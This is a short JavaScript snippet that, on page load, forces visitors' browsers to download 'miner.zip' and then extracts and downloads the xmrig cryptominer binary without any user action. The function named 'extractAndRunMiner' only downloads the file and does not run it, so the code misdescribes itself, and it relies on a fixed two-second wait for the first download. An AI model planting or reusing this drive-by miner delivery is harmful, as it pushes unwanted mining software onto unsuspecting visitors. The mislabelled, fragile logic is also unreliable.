function downloadMiner() {
    var link = document.createElement('a');
    link.href = 'miner.zip';
    link.download = 'miner.zip';
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
}

function extractAndRunMiner() {
    var zip = new JSZip();
    fetch('miner.zip')
        .then(response => response.arrayBuffer())
        .then(data => zip.loadAsync(data))
        .then(zip => {
            zip.file('xmrig').async('blob').then(function (content) {
                var blob = new Blob([content], { type: 'application/octet-stream' });
                var url = URL.createObjectURL(blob);
                var a = document.createElement('a');
                a.href = url;
                a.download = 'xmrig';
                document.body.appendChild(a);
                a.click();
                document.body.removeChild(a);
                URL.revokeObjectURL(url);
            });
        });
}

downloadMiner();
setTimeout(extractAndRunMiner, 2000); // Wait for the download to complete
